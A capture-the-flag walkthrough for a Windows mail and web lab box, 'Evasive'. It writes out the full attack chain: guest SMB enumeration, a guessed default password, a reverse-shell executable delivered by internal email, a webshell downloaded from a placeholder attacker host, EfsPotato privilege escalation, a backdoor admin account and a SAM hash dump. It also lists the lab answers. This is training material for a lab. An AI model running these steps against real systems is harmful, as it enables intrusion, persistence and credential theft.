# Evasive — Full Walkthrough

<div align="center">

<img src="assets/evasive-hero.png" alt="Evasive — HackSmarter Labs Windows Mail & Web CTF walkthrough" width="760"/>

**HackSmarter Labs · Windows CTF · Medium**  
**Target:** `10.0.17.193` · `winserver01.hs`  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN) · **Date:** 2026-12-23 UTC

[README](README.md) · [Answers](answers.txt) · [Evidence](evidence/)

</div>

---

## 🎯 Engagement Metadata

| Field | Value |
| :--- | :--- |
| **Engagement** | Evasive |
| **Platform** | HackSmarter Labs |
| **Platform Type** | Windows Mail & Web CTF (Medium) |
| **Target IP** | `10.0.17.193` |
| **Hostname** | `winserver01.hs` (`WINSERVER01`) |
| **OS** | Windows Server 2022 Build 20348 x64 |
| **Difficulty** | Medium |
| **Author** | Sharat S Unnithan |
| **Date** | 2026-12-23 UTC |
| **GitHub** | `https://github.com/SHARAT-S-UNNITHAN/Evasive` |
| **Company being bought** | `AI is the Future Corp` |
| **Administrator NTLM hash** | `4366ec0f86e29be2a4a5e87a1ba922ec` |
| **Credit card number** | `1234-5555-6666-8521` |

---

## 📖 Box Summary

> Evasive is a Windows Mail and Web Server challenge. The objective is to gain system access and extract sensitive information a threat actor could use. The rules of engagement make the mail service anti-bruteforce protected, so password spraying is off the table — enumeration and default-password logic must do the work.
>
> The chain starts with anonymous SMB access to a readable `docs` share. Two leaked PDFs reveal the internal workflow (alfonso asks Roger to send an executable by email) and the default-password pattern (`NewUser2024!`). The current-year variant `NewUser2025!` authenticates `roger` on the first try. Using Roger's SMTP access, an executable is mailed to `alfonso@winserver01.hs`; the internal mail workflow executes it and a shell connects back as `winserver01\alfonso`. From there, `merger_info.pdf` gives the company answer and an active KeePass window in alfonso's console session leaks the credit card. To reach SYSTEM, an ASPX webshell is placed in the IIS web root and runs as `iis apppool\defaultapppool` with `SeImpersonatePrivilege`; EfsPotato elevates to `nt authority\system`, creates local admin `0xb0b`, enables `LocalAccountTokenFilterPolicy`, and the SAM dump yields the Administrator NTLM hash.

### Core Concepts Introduced in This Box

| Concept | Tool/Artifact | Significance |
| :--- | :--- | :--- |
| **Guest SMB exposure** | `docs` share READ; RID users `alfonso`, `roger` | Unauthenticated share access leaks internal documents and usernames |
| **Default password pattern** | `NewUser2024!` → `NewUser2025!` | Single guessed year variant; staying within anti-bruteforce rules |
| **Internal mail trust** | Mailed EXE executed by alfonso's workflow | Trusted internal sender + attachment opening yields user shell |
| **Sensitive data on disk / desktop** | `merger_info.pdf`, `Database.kdbx`, open KeePass | File read + session screenshot expose company and credit card answers |
| **IIS app pool impersonation** | `iis apppool\defaultapppool`, `SeImpersonatePrivilege` | Standard Windows web-shell privilege-escalation precondition |
| **EfsPotato** | MS-EFSR `EfsRpcEncryptFileSrv` token impersonation | Local privilege escalation from service account to `nt authority\system` |
| **SAM secret extraction** | `nxc smb ... --sam` | Recovers the Administrator NTLM hash for the final answer |

---

## 📁 Repository Structure

| File/Folder | Description |
| :--- | :--- |
| `README.md` | Answers at a glance, attack path, screenshot gallery, private-artifact policy |
| `Guide.md` | Full detailed step-by-step walkthrough (this file) |
| `answers.txt` | Three required answers with attack-chain summary |
| `Evasive_Walkthrough.txt` | Plain-text walkthrough notes |
| `assets/evasive-hero.png` | Hero banner |
| `assets/screenshots/` | 11 sanitized screenshots (including the live KeePass credit-card crop) |
| `evidence/` | 6 sanitized transcript files (recon, SMB/docs, mail shell, alfonso exfil, IIS/EfsPotato, SAM) |
| `.gitignore` | Blocks databases, binaries, webshells, captures and private artifacts |

> **Private artifacts not published:** the KeePass database `Database.kdbx`, reverse-shell payload binary/source, the ASPX webshell, EfsPotato binaries, raw console captures/raw screenshots, full SAM dump lines beyond the Administrator answer, and the attacker VPN IP (`<ATTACKER_IP>`) remain outside this repository. See the "Private Artifacts Not Included — and Why" section in `README.md`.

---

## 🔍 Phase 1: Reconnaissance

### 1.1 Nmap Service Scan

```bash
nmap -Pn -n -p 25,80,110,135,139,143,445,587,3389,5985 --open -sV 10.0.17.193
```

**Output:**

```text
PORT     STATE SERVICE       VERSION
25/tcp   open  smtp          hMailServer smtpd
80/tcp   open  http          Microsoft IIS httpd 10.0
110/tcp  open  pop3          hMailServer pop3d
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
143/tcp  open  imap          hMailServer imapd
445/tcp  open  microsoft-ds?
587/tcp  open  smtp          hMailServer smtpd
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)

Service Info: Host: winserver01.hs; OS: Windows
CPE: cpe:/o:microsoft:windows
```

**Interpretation:**

- `25/587` — hMailServer SMTP; internal mail path and the anti-bruteforce-protected component
- `80` — IIS 10.0; later used to host an ASPX webshell
- `110/143` — hMailServer POP3/IMAP; same credentials as the Windows users
- `445` — SMB; guest enumeration and the writable-by-design `docs` share
- `3389/5985` — RDP/WinRM; not needed for this chain
- Host is `winserver01.hs`, Windows Server 2022 Build 20348

![Nmap scan of 10.0.17.193 showing mail, IIS, SMB, RDP and WinRM](assets/screenshots/01-recon-nmap.png)

**Sanitized transcript:** [`evidence/recon_nmap_redacted.txt`](evidence/recon_nmap_redacted.txt)

---

## 📂 Phase 2: Guest SMB and the docs Share

### 2.1 Share and User Enumeration

```bash
nxc smb 10.0.17.193 -u guest -p '' --shares
nxc smb 10.0.17.193 -u guest -p '' --rid
```

**Output (key lines):**

```text
SMB  10.0.17.193  445  WINSERVER01  [+] Winserver01\guest:
SMB  10.0.17.193  445  WINSERVER01  Share           Permissions     Remark
SMB  10.0.17.193  445  WINSERVER01  docs            READ
SMB  10.0.17.193  445  WINSERVER01  IPC$            READ            Remote IPC

SMB  10.0.17.193  445  WINSERVER01  500: WINSERVER01\Administrator (SidTypeUser)
SMB  10.0.17.193  445  WINSERVER01  1000: WINSERVER01\alfonso (SidTypeUser)
SMB  10.0.17.193  445  WINSERVER01  1001: WINSERVER01\roger (SidTypeUser)
```

**Interpretation:**

- `docs` is readable as guest — an unauthenticated data leak
- The two non-default users are `alfonso` and `roger`; either could be a mail user

![Guest SMB enumeration reveals the readable docs share and users alfonso and roger](assets/screenshots/02-smb-guest-enum.png)

### 2.2 Pull and Read the PDFs

```bash
smbclient //10.0.17.193/docs -U 'guest%' \
  -c 'get mail_doc.pdf; get old_user_setup_doc.pdf'

pdftotext mail_doc.pdf -
pdftotext old_user_setup_doc.pdf -
exiftool mail_doc.pdf | grep -iE 'author|creator|title'
```

**Output:**

```text
Hello Roger:
Can you send me the EXE program via email once you are done with it?
Sincerely,
Alfonso
```

```text
For new users:
Please set them up with the default password of NewUser2024!
Sincerely,
Roger
```

```text
Author                         : alfonso@winserver01.hs
Creator                        : ReportLab PDF Library - www.reportlab.com
Title                          : Program
```

**Interpretation:**

- `mail_doc.pdf` (authored by `alfonso@winserver01.hs`) establishes the internal workflow: Roger sends executables to Alfonso by email
- `old_user_setup_doc.pdf` documents the default password pattern: `NewUser2024!`
- The lab hint says the password “is the year” — try the current-year variant once

![docs share PDFs reveal the mail request and the NewUser2024 default password](assets/screenshots/03-docs-pdfs-passwords.png)

**Sanitized transcript:** [`evidence/smb_guest_docs_redacted.txt`](evidence/smb_guest_docs_redacted.txt)

### 2.3 Test the Year-Based Default Password (Single Attempt)

The mail service is equipped with an anti-bruteforce mechanism. We avoid spraying and test only the year variant of the documented default:

```bash
nxc smb 10.0.17.193 -u roger -p 'NewUser2025!' --shares
```

**Output (key lines):**

```text
SMB  10.0.17.193  445  WINSERVER01  [+] Winserver01\roger:NewUser2025!
SMB  10.0.17.193  445  WINSERVER01  docs            READ
```

The same credential works on hMailServer POP3; Roger's mailbox is empty:

```bash
curl --url 'pop3://10.0.17.193/' --user 'roger@winserver01.hs:NewUser2025!'
# +OK Mailbox locked and ready
# +OK 0 messages (0 octets)
```

Because Roger's mailbox is empty but he has SMTP access, the next step is to send the requested executable to Alfonso.

---

## 📧 Phase 3: Internal Mail → alfonso Shell

### 3.1 Prepare the Payload and Listener (Sanitized)

An x86-64 Windows reverse-shell executable (not published in this repository) was built for the lab and served to the listener on port `4445`. The attacker tunnel IP is redacted as `<ATTACKER_IP>` throughout the published material.

```bash
nc -lvnp 4445
# listening on [any] 4445 ...
```

### 3.2 Send the Executable as Roger

`swaks` sends an authenticated SMTP message from `roger@winserver01.hs` to `alfonso@winserver01.hs` with the executable attached as an octet-stream — matching the request in `mail_doc.pdf`:

```bash
swaks --to 'alfonso@winserver01.hs' --from 'roger@winserver01.hs' \
  --header 'Subject: mail_doc - executable' \
  --body 'Here is the executable you asked for:' \
  --attach-type application/octet-stream \
  --server 10.0.17.193 --port 25 --auth LOGIN \
  --auth-user 'roger@winserver01.hs' --auth-password 'NewUser2025!' \
  --attach @payload.exe
```

**Server response:**

```text
<-  250 Queued (1.5 seconds)
<-  221 goodbye
```

### 3.3 Catch the Callback

```text
connect to [<ATTACKER_IP>] from (UNKNOWN) [10.0.17.193] 49970
SHELL-READY
Microsoft Windows [Version 10.0.20348.4171]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\Tasks\mail> whoami
winserver01\alfonso

C:\Windows\Tasks\mail> hostname
Winserver01
```

The shell lands in `C:\Windows\Tasks\mail` — the mail-processing context. Alfonso is a member of `Remote Desktop Users`, and `query session` shows an active console session (`console`, Session 1) with `KeePass.exe` running in it.

![roger:NewUser2025! authenticates and a mail with an executable is sent to alfonso](assets/screenshots/04-roger-mail-executable.png)

![Reverse shell connects back as winserver01\alfonso and lists Desktop and Documents](assets/screenshots/05-alfonso-shell.png)

**Sanitized transcript:** [`evidence/mail_delivery_shell_redacted.txt`](evidence/mail_delivery_shell_redacted.txt)

---

## 💾 Phase 4: Enumerate alfonso's Files and Compromise the Desktop

### 4.1 Read Desktop and Documents

```text
C:\Windows\Tasks\mail> dir C:\Users\alfonso\Desktop
10/12/2025  09:23 PM             1,604 merger_info.pdf
10/12/2025  09:22 PM             2,308 Microsoft Edge.lnk

C:\Windows\Tasks\mail> dir C:\Users\alfonso\Documents
10/12/2025  10:16 PM             2,423 Database.kdbx
10/12/2025  09:24 PM               133 mail.ps1
```

Three valuable artifacts are present: the merger memo, a KeePass database, and the mail-processing script.

### 4.2 Exfiltrate via the docs Share

Stage the files on the `docs` share root (`C:\Docs`) and pull them as guest:

```text
C:\Windows\Tasks\mail> copy C:\Users\alfonso\Desktop\merger_info.pdf C:\Docs
C:\Windows\Tasks\mail> copy C:\Users\alfonso\Documents\Database.kdbx C:\Docs
C:\Windows\Tasks\mail> copy C:\Users\alfonso\Documents\mail.ps1 C:\Docs
```

```bash
smbclient //10.0.17.193/docs -U 'guest%' \
  -c 'get merger_info.pdf; get Database.kdbx; get mail.ps1'
pdftotext merger_info.pdf -
```

**Output:**

```text
Hello Boss:
I have asked Roger to finalize the program so that we can merge the data from the company
we are buying.
The stock value of our company will go up on once we buy the AI is the Future Corp
Sincerely,
Alfonso
```

**Interpretation:** the company being bought is **`AI is the Future Corp`**.

![merger_info.pdf reveals the company being bought is AI is the Future Corp](assets/screenshots/06-merger-info-company.png)

**Sanitized transcript:** [`evidence/alfonso_exfil_redacted.txt`](evidence/alfonso_exfil_redacted.txt)

### 4.3 Hidden Console Screenshot → KeePass Credit Card

`KeePass.exe` is running in alfonso's active console session (Session 1). A PowerShell helper is fetched from the attacker's temporary web server (redacted as `<ATTACKER_IP>`), hides the shell windows, and captures the primary screen to `C:\Docs`:

```powershell
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
# Hide 0xb0b / cmd / powershell / conhost main windows without closing the shell
$bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$bmp = New-Object System.Drawing.Bitmap $bounds.Width, $bounds.Height
$graphics = [System.Drawing.Graphics]::FromImage($bmp)
$graphics.CopyFromScreen($bounds.Location, [System.Drawing.Point]::Empty, $bounds.Size)
$bmp.Save('C:\Docs\screen2.png', [System.Drawing.Imaging.ImageFormat]::Png)
```

Retrieve the screenshot over guest SMB:

```bash
smbclient //10.0.17.193/docs -U 'guest%' -c 'get screen2.png'
# getting file \screen2.png of size 309034 as screen2.png
```

The captured frame (cropped below to the KeePass entry) shows the open KeePass window with the credit card number:

**`1234-5555-6666-8521`**

![KeePass window on alfonso's console reveals the credit card number 1234-5555-6666-8521](assets/screenshots/07-keepass-credit-card.png)

> `Database.kdbx` and the raw full-screen capture are not published; only the cropped credit-card entry is shown.

---

## 🪟 Phase 5: IIS Webshell and SeImpersonatePrivilege

Listening shell privileges are not enough to reach administrator secrets, so the chain uses IIS on port 80. An ASPX command shell (source omitted from the repository) is downloaded to the web root from the alfonso shell:

```powershell
powershell -NoP -ExecutionPolicy Bypass -Command \
  "Invoke-WebRequest http://<ATTACKER_IP>:8080/shell.aspx -OutFile C:\inetpub\wwwroot\shell.aspx"
```

Verify execution context and privileges:

```bash
curl 'http://10.0.17.193/shell.aspx?c=whoami'
# iis apppool\defaultapppool

curl 'http://10.0.17.193/shell.aspx?c=whoami%20/priv'
```

**Output (key lines):**

```text
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                               State
============================= ========================================= ========
...
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
...
```

**Interpretation:**

- Code executes as `iis apppool\defaultapppool`
- `SeImpersonatePrivilege` is **Enabled** — a token-impersonation primitive suitable for EfsPotato

![ASPX webshell runs as iis apppool\defaultapppool with SeImpersonatePrivilege enabled](assets/screenshots/08-iis-webshell-seimpersonate.png)

**Sanitized transcript:** [`evidence/iis_efspotato_system_redacted.txt`](evidence/iis_efspotato_system_redacted.txt)

---

## ⚡ Phase 6: EfsPotato → SYSTEM

### 6.1 Download and Compile on Target

`EfsPotato.cs` is fetched to `C:\Windows\Temp` and compiled with the built-in .NET Framework C# compiler:

```text
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /nologo /out:C:\Windows\Temp\EfsPotato.exe C:\Windows\Temp\EfsPotato.cs -nowarn:1691,618
```

### 6.2 Run EfsPotato

```text
C:\Windows\Temp\EfsPotato.exe whoami
```

**Output:**

```text
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
[+] Current user: IIS APPPOOL\DefaultAppPool
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=c18390)
[+] Get Token: 888
[!] process with pid: 5308 created.
==============================
nt authority\system
```

**Interpretation:** EfsRpcEncryptFileSrv coerces an authentication to the local EFSRPC pipe under the SYSTEM account; EfsPotato captures and duplicates that token and starts `cmd.exe` with it. The result is `nt authority\system`.

![EfsPotato elevates from IIS app pool to nt authority\system](assets/screenshots/09-efspotato-system.png)

---

## 🗝️ Phase 7: Local Admin and SAM Dump

### 7.1 Create a Local Administrator and Allow Remote Token Use

Using EfsPotato to run commands as SYSTEM:

```text
C:\Windows\Temp\EfsPotato.exe "cmd.exe /c net user 0xb0b Password123! /add && net localgroup administrators 0xb0b /add"
# The command completed successfully.
# The command completed successfully.

C:\Windows\Temp\EfsPotato.exe "cmd.exe /c reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"
# The operation completed successfully.
```

`LocalAccountTokenFilterPolicy=1` removes the remote UAC filtering of the local admin token, so `0xb0b` can authenticate to SMB with full administrative rights.

### 7.2 Dump SAM

```bash
nxc smb 10.0.17.193 -u 0xb0b -p 'Password123!' --shares
nxc smb 10.0.17.193 -u 0xb0b -p 'Password123!' --sam
```

**Output (key lines):**

```text
SMB  10.0.17.193  445  WINSERVER01  [+] Winserver01\0xb0b:Password123! (Pwn3d!)
SMB  10.0.17.193  445  WINSERVER01  [*] Dumping SAM hashes
SMB  10.0.17.193  445  WINSERVER01  Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
```

**Interpretation:** the Administrator NTLM hash is **`4366ec0f86e29be2a4a5e87a1ba922ec`** (full SAM record: `Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::`).

![SAM dump reveals Administrator NTLM hash 4366ec0f86e29be2a4a5e87a1ba922ec](assets/screenshots/10-sam-admin-ntlm-hash.png)

**Sanitized transcript:** [`evidence/sam_admin_ntlm_redacted.txt`](evidence/sam_admin_ntlm_redacted.txt)

---

## 🏁 Phase 8: Final Answers

| Question | Answer | Source |
| :--- | :--- | :--- |
| Company being bought? | `AI is the Future Corp` | `merger_info.pdf` on alfonso's Desktop |
| Administrator NTLM hash? | `4366ec0f86e29be2a4a5e87a1ba922ec` | SAM dump via EfsPotato SYSTEM → local admin `0xb0b` |
| Credit card number? | `1234-5555-6666-8521` | Unlocked KeePass window captured in alfonso's active console session |

![Evasive answers summary: AI is the Future Corp, Administrator NTLM 4366ec0f86e29be2a4a5e87a1ba922ec, credit card 1234-5555-6666-8521](assets/screenshots/11-answers-summary.png)

> **Lab-artifact note:** No cleanup was performed during the live run. The `0xb0b` local administrator, `shell.aspx`, and EfsPotato files in `C:\Windows\Temp` were left on the target and are not claimed to have been removed.

---

## 📦 Evidence Index

| Evidence file | What it shows |
| :--- | :--- |
| [`recon_nmap_redacted.txt`](evidence/recon_nmap_redacted.txt) | Nmap services and host identification (`winserver01.hs`, Windows Server 2022) |
| [`smb_guest_docs_redacted.txt`](evidence/smb_guest_docs_redacted.txt) | Guest SMB shares, RID users, `docs` PDFs, year-based default password, POP3 check |
| [`mail_delivery_shell_redacted.txt`](evidence/mail_delivery_shell_redacted.txt) | SMTP delivery as Roger, callback as `winserver01\alfonso`, session and KeePass discovery |
| [`alfonso_exfil_redacted.txt`](evidence/alfonso_exfil_redacted.txt) | Copying files to `C:\Docs`, exfil over guest SMB, `merger_info.pdf` answer, hidden screenshot → credit card |
| [`iis_efspotato_system_redacted.txt`](evidence/iis_efspotato_system_redacted.txt) | ASPX webshell execution as `iis apppool\defaultapppool`, `SeImpersonatePrivilege`, EfsPotato → SYSTEM |
| [`sam_admin_ntlm_redacted.txt`](evidence/sam_admin_ntlm_redacted.txt) | Creating `0xb0b` admin, `LocalAccountTokenFilterPolicy=1`, remote SAM dump and Administrator hash |

---

## 🔒 Private Artifacts Not Included — and Why

| Artifact | Why Not Published |
|---|---|
| `Database.kdbx` | Live credential store containing secrets beyond the required answer |
| `0xb0b.exe` reverse-shell binary/source | Live payload; session- and infrastructure-specific |
| `shell.aspx` ASPX webshell and EfsPotato binaries | Live exploitation tools; environment-specific |
| Attacker VPN IP / callback and helper-server addresses | Infrastructure-specific; redacted as `<ATTACKER_IP>` |
| Raw console captures and full raw screenshots | May contain session data, tokens or unrelated system detail |
| `mail.ps1` contents | Not required to explain the chain; host-specific processing logic |
| Full SAM dump lines beyond Administrator | Unnecessary credential material for unrelated local accounts |

**Why this is safe:** every private artifact is replaced by a sanitized transcript, the exact command used, and a description of what it demonstrated. Readers can reproduce the path in an authorized lab without the repository distributing live databases, payloads, webshells or session captures.

> **Disclaimer:** This walkthrough is for authorized lab assessment and defensive learning only. Do not run these techniques against systems you do not own or have explicit written permission to test.

---

## 📚 References

- **Platform:** [HackSmarter Labs](https://www.hacksmarter.org/)
- **Mail server:** hMailServer (SMTP 25/587, POP3 110, IMAP 143)
- **Web server:** Microsoft IIS 10.0 on Windows Server 2022
- **Privilege escalation:** EfsPotato (MS-EFSR `EfsRpcEncryptFileSrv`) with `SeImpersonatePrivilege`
- **Required answers:** [`answers.txt`](answers.txt)
- **Screenshots & overview:** [`README.md`](README.md)
